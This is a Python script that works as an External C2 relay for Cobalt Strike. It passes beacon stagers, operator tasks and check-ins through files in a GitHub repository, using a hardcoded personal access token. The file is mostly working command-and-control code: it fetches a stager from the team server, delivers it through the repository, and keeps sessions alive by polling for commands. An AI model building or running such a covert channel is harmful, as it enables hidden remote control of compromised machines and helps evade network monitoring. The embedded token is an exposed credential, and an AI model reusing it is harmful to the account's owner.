#!/usr/bin/env python3
import socket
import sys
import os
from time import sleep
import struct
import requests
import base64
import json

# ===== GITHUB CONFIGURATION =====
GITHUB_PAT = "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"  # Your PAT
GH_OWNER = "UnsaltedHash42"
GH_REPO = "TotesLegit"
GITHUB_API_BASE = "https://api.github.com"
# ===== END CONFIG =====

def createSocket():
    d = {}
    # Get IP and port from command line args or use defaults
    if len(sys.argv) >= 3:
        cs_ip = sys.argv[1]
        cs_port = int(sys.argv[2])
    else:
        cs_ip = '127.0.0.1'
        cs_port = 2222
    
    print("Connecting to CS at %s:%d" % (cs_ip, cs_port))
    d['sock'] = socket.create_connection((cs_ip, cs_port))
    d['state'] = 1
    return (d)

def recv_frame(sock):
    try:
        chunk = sock.recv(4)
    except:
        return b""
    if len(chunk) < 4:
        return b""
    slen = struct.unpack('<I', chunk)[0]
    chunk = sock.recv(slen)
    while len(chunk) < slen:
        chunk = chunk + sock.recv(slen - len(chunk))
    return chunk

def send_frame(sock, chunk):
    slen = struct.pack('<I', len(chunk))
    sock.sendall( slen + chunk )

def getStage(sock):
    send_frame(sock, b"arch=x64")  # Match your beacon architecture
    send_frame(sock, b"pipename=srvsvc-1-5-5-04843")  # Pipe name the BEACON will create (not stager pipe)
    send_frame(sock, b"block=100")
    send_frame(sock, b"go")
    stager = recv_frame(sock)
    return stager

def closeSocket(socket):
    sock.close()

# ===== GITHUB API FUNCTIONS =====
def github_read_beacon(session_name):
    """Read beacon output from GitHub (.bea file)"""
    filename = session_name + ".bea"
    url = "%s/repos/%s/%s/contents/beacon_data/%s" % (GITHUB_API_BASE, GH_OWNER, GH_REPO, filename)
    headers = {"Authorization": "token %s" % GITHUB_PAT}
    
    try:
        response = requests.get(url, headers=headers, timeout=5)
        if response.status_code == 200:
            content = response.json()
            # GitHub returns Base64, decode it
            encoded = content['content'].replace('\n', '')
            data = base64.b64decode(encoded)
            
            # Debug: Show Base64 length and decoded length
            file_sha = content.get('sha', None)
            print("Read %d bytes (Base64: %d chars) from GitHub for %s → decoded: %d bytes (SHA: %s)" % 
                  (len(encoded), len(encoded), session_name, len(data), file_sha[:8] if file_sha else 'None'))
            
            # Debug: Show first 8 bytes in hex for verification
            if len(data) > 0:
                hex_preview = ' '.join(['%02x' % b for b in data[:8]])
                print("  First 8 bytes (hex): %s" % hex_preview)
            
            # Verify Base64 length matches expected (for debugging)
            # 132 bytes should be 176 Base64 chars, not 264
            expected_b64 = ((len(data) + 2) // 3) * 4
            if len(encoded) != expected_b64:
                print("  ⚠️ WARNING: Base64 size mismatch (%d chars, expected %d for %d bytes)" % 
                      (len(encoded), expected_b64, len(data)))
                print("  ⚠️ This might be corrupted/stale data from GitHub")
                print("  ⚠️ File might have old data mixed with new - consider cleaning GitHub")
            
            # Skip "go" marker - not a real check-in, just initialization signal
            if len(data) == 2 and data == b'go':
                # This is still the "go" marker - beacon hasn't written check-in yet
                pass  # Will be handled by caller
            elif len(data) > 200:
                # Suspiciously large - might be corrupted or multiple writes concatenated
                print("  ⚠️ WARNING: File size is unusually large (%d bytes)" % len(data))
                print("  ⚠️ This might indicate file corruption or stale data")
                print("  ⚠️ Recommendation: Clean GitHub and restart beacon")
            
            return data, file_sha
        else:
            return None, None
    except Exception as e:
        print("GitHub read error: %s" % str(e))
        return None, None

def github_write_task(session_name, data, sha=None):
    """Write C2 task to GitHub (.beb file) - FIX: Delete old file first to ensure freshness"""
    filename = session_name + ".beb"
    url = "%s/repos/%s/%s/contents/beacon_tasks/%s" % (GITHUB_API_BASE, GH_OWNER, GH_REPO, filename)
    headers = {"Authorization": "token %s" % GITHUB_PAT}
    
    # Encode data as Base64 (Python 3: base64.b64encode returns bytes, decode to string)
    encoded_data = base64.b64encode(data).decode('utf-8')
    
    # Check if file exists and get SHA
    if not sha:
        try:
            existing = requests.get(url, headers=headers, timeout=5)
            if existing.status_code == 200:
                sha = existing.json().get('sha')
        except:
            pass
    
    # FIX: If file exists, DELETE it first
    # This forces GitHub to accept the new file as a fresh write, preventing
    # the race condition where C beacon reads old 77-byte file instead of new 48-byte file
    if sha:
        print(f"[-] Deleting old task file for {session_name} (SHA: {sha}) to avoid race condition...")
        delete_payload = {
            "message": "Delete old task for %s" % session_name,
            "sha": sha
        }
        try:
            requests.delete(url, headers=headers, data=json.dumps(delete_payload), timeout=5)
            # Give GitHub a moment to propagate the deletion
            sleep(0.5)
        except Exception as e:
            print(f"Error deleting old task: {e}")
            # Continue anyway, might just fail the write if not deleted

    # Prepare payload for NEW file creation (no SHA needed since we deleted it)
    payload = {
        "message": "C2 task for %s" % session_name,
        "content": encoded_data
    }
    
    try:
        # Using PUT to create new file
        response = requests.put(url, headers=headers, data=json.dumps(payload), timeout=5)
        if response.status_code in [200, 201]:
            print("Wrote %d bytes to GitHub for %s" % (len(data), session_name))
            return True
        else:
            print("GitHub write failed: %s" % response.text[:100])
            return False
    except Exception as e:
        print("GitHub write error: %s" % str(e))
        return False

def github_clean_file(session_name, file_ext, sha):
    """Delete a file from GitHub after reading it"""
    filename = session_name + file_ext
    # Determine directory based on file extension
    if file_ext == ".bea":
        directory = "beacon_data"
    elif file_ext == ".beb":
        directory = "beacon_tasks"
    else:
        directory = "beacon_data"  # default
    
    url = "%s/repos/%s/%s/contents/%s/%s" % (GITHUB_API_BASE, GH_OWNER, GH_REPO, directory, filename)
    headers = {"Authorization": "token %s" % GITHUB_PAT}
    
    payload = {
        "message": "Clean up %s" % filename,
        "sha": sha
    }
    
    try:
        response = requests.delete(url, headers=headers, data=json.dumps(payload), timeout=5)
        return response.status_code == 200
    except:
        return False

def check_github_for_sessions():
    """List all .bea files on GitHub to find active sessions"""
    url = "%s/repos/%s/%s/contents/beacon_data" % (GITHUB_API_BASE, GH_OWNER, GH_REPO)
    headers = {"Authorization": "token %s" % GITHUB_PAT}
    
    try:
        response = requests.get(url, headers=headers, timeout=5)
        if response.status_code == 200:
            files = response.json()
            return [f['name'] for f in files if f['name'].endswith('.bea')]
        else:
            return []
    except Exception as e:
        print("Error listing GitHub files: %s" % str(e))
        return []

# ===== END GITHUB FUNCTIONS =====

beacons = {}

print("Starting GitHub External C2 Controller...")
print("GitHub Config: %s/%s" % (GH_OWNER, GH_REPO))
print("Waiting for beacon sessions...")

while(True):
  # Check GitHub for new sessions
  github_files = check_github_for_sessions()
  
  if github_files:
      print(f"[*] Detected {len(github_files)} beacon file(s): {github_files}")
  
  for github_file in github_files:
    session_name = github_file[:-4]  # Remove .bea extension
    ffile = github_file  # Keep original filename reference
    
    sys.stdout.flush()
    
    # Check if beacon has data to send
    data, sha = github_read_beacon(session_name)
    
    if ffile not in beacons:
      # New session detected
      if data and len(data) > 0:
        print("New beacon: %s" % session_name)
        beacons[ffile] = createSocket()
        
        # Get the stager from CS
        ret = getStage(beacons[ffile]['sock'])
        if len(ret) > 0:
            print("got %s bytes stager" % len(ret))
            # Write stager to GitHub
            github_write_task(session_name, ret)
        
        # Keep "go" file - beacon will update it with check-in data
        # The beacon will overwrite it with check-in data
        # Also, don't set state to 2 yet - wait for first real check-in
        
        # Store that we've sent the stager, but wait for beacon to check in
        beacons[ffile]['state'] = 1  # State 1 = stager sent, waiting for check-in
      else:
        # Session file exists but no data yet, skip for now
        pass
    else:
      # Existing session
      if data and len(data) > 0:
        # Beacon has data to send to CS
        sock = beacons[ffile]['sock']
        
        # Check if this is the first check-in (state 1 = stager sent, waiting for check-in)
        is_first_checkin = (beacons[ffile].get('state') == 1)
        
        # Skip "go" marker (2 or 3 bytes due to Base64 padding) - not a real check-in
        if (len(data) == 2 and data == b"go") or (len(data) == 3 and data[:2] == b"go"):
            if is_first_checkin:
                print(f"⚠️ Still waiting for real check-in (got 'go' marker, {len(data)} bytes)")
            continue
        
        print(f"📤 Beacon data: {len(data)} bytes")
        if is_first_checkin:
            print(f"🎯 FIRST CHECK-IN - This should register the beacon in CS")
            # First check-in must be ≤128 bytes for RSA decryption
            # CS rejects larger check-ins with "Data must not be longer than 128 bytes"
            if len(data) > 128:
                print(f"⚠️ WARNING: First check-in is {len(data)} bytes (max 128 for RSA decryption)")
                print(f"⚠️ CS will reject this! This usually means:")
                print(f"   - Multiple beacons are interfering with frames")
                print(f"   - Frame corruption or mixing")
                print(f"   - Beacon is sending wrong data format")
                print(f"⚠️ Try running with only ONE beacon at a time")
        
        try:
            send_frame(sock, data)
            print(f"✅ Sent {len(data)} bytes to CS (beacon check-in)")
            # Store last data for keep-alive purposes
            beacons[ffile]['last_data'] = data
            
            # Mark as checked in
            if is_first_checkin:
                beacons[ffile]['state'] = 2
                print(f"✅ Beacon registered in CS (state -> 2)")
        except Exception as e:
            print(f"[-] Error sending to CS: {e}")
            continue
        
        # Clean up the .bea file on GitHub
        if sha:
            github_clean_file(session_name, ".bea", sha)
            print(f"✅ Cleaned up check-in file")
        
        # Give CS time to process check-in
        sleep(0.5)
        
        # Poll CS immediately after check-in to get any pending commands
        try:
            send_frame(sock, b"")  # Empty frame (not single null byte)
            print("Polling CS for commands...")
            sock.settimeout(2.0)
            ret = recv_frame(sock)
            sock.settimeout(None)
            if len(ret) > 1 and len(ret) < 100000:  # Not a stager
                print(f"📥 Command from CS: {len(ret)} bytes")
                github_write_task(session_name, ret)
            elif len(ret) == 1:
                # Single-byte response is empty task (keep-alive)
                # Must be relayed to beacon to keep session alive
                print("📤 Empty task from CS (single byte) - relaying to beacon to keep session alive")
                github_write_task(session_name, ret)
            elif len(ret) == 0:
                if is_first_checkin:
                    print("⚠️ CS returned empty on FIRST check-in - beacon may not be registered")
                    print("⚠️ This could mean CS didn't recognize the check-in frame")
                else:
                    print("⚠️ CS returned empty response (beacon may not be registered for commands)")
            else:
                print(f"⚠️ CS returned {len(ret)} bytes (unexpected size)")
        except socket.timeout:
            print("⚠️ CS did not respond within timeout (commands may not be routing through External C2)")
            sock.settimeout(None)
        except Exception as e:
            print(f"⚠️ Error polling CS: {type(e).__name__}: {e}")
            import traceback
            traceback.print_exc()
      else:
        # No new data from beacon, but check for commands from CS
        # Poll CS continuously for commands (beacon data polling happens separately)
        if beacons[ffile]['state'] == 2:
            try:
                sock = beacons[ffile]['sock']
                
                # CRITICAL: External C2 beacons need periodic keep-alive frames
                # Even when the beacon is sleeping (90s), CS needs to see activity
                # Send the last beacon data periodically to keep the session alive
                if 'last_data' in beacons[ffile] and beacons[ffile]['last_data']:
                    # Track polling pattern - send beacon data every 3 polls to keep session alive
                    # This ensures CS sees activity every ~3 seconds (1s sleep * 3)
                    if 'poll_count' not in beacons[ffile]:
                        beacons[ffile]['poll_count'] = 0
                    beacons[ffile]['poll_count'] += 1
                    
                    # Every 3rd poll, send last beacon data as keep-alive
                    # This simulates periodic check-ins even when beacon is sleeping
                    if beacons[ffile]['poll_count'] % 3 == 0:
                        send_frame(sock, beacons[ffile]['last_data'])
                    else:
                        send_frame(sock, b"")
                else:
                    # No last data yet, just poll with empty frame
                    send_frame(sock, b"")
                
                sock.settimeout(0.5)
                ret = recv_frame(sock)
                sock.settimeout(None)
                
                if len(ret) > 1 and len(ret) < 100000:  # Not a stager
                    print(f"\n📥 COMMAND FROM CS: {len(ret)} bytes for {session_name}")
                    # Debug: Show first 8 bytes in hex
                    hex_preview = ' '.join(['%02x' % b for b in ret[:8]])
                    print(f"   Command first 8 bytes (hex): {hex_preview}")
                    # Debug: Calculate expected Base64 length
                    expected_b64_len = ((len(ret) + 2) // 3) * 4
                    print(f"   Expected Base64 length: {expected_b64_len} chars for {len(ret)} bytes")
                    github_write_task(session_name, ret)
                    print(f"✅ Wrote {len(ret)} bytes to GitHub: {session_name}.beb")
                elif len(ret) == 1:
                # Single-byte response is empty task (keep-alive)
                # Must be relayed to beacon to keep session alive
                    github_write_task(session_name, ret)
                elif len(ret) == 0:
                    # Empty response - CS might not be routing commands
                    # This could indicate CS isn't seeing the beacon as active
                    # The periodic beacon data refresh should help
                    pass
                else:
                    # Unexpected size - log it
                    if len(ret) >= 100000:
                        print(f"⚠️ CS returned large response ({len(ret)} bytes) - might be stager or error")
            except socket.timeout:
                # Timeout is normal when CS has no commands - keep polling
                beacons[ffile]['sock'].settimeout(None)
            except Exception as e:
                # Connection might be dead
                print(f"\n⚠️ Connection error during poll for {session_name}: {type(e).__name__}: {e}")
                try:
                    beacons[ffile]['sock'].close()
                except:
                    pass
                del beacons[ffile]
      print(".", end=' ')
      sys.stdout.flush()  # Ensure output is visible
  sleep(1)
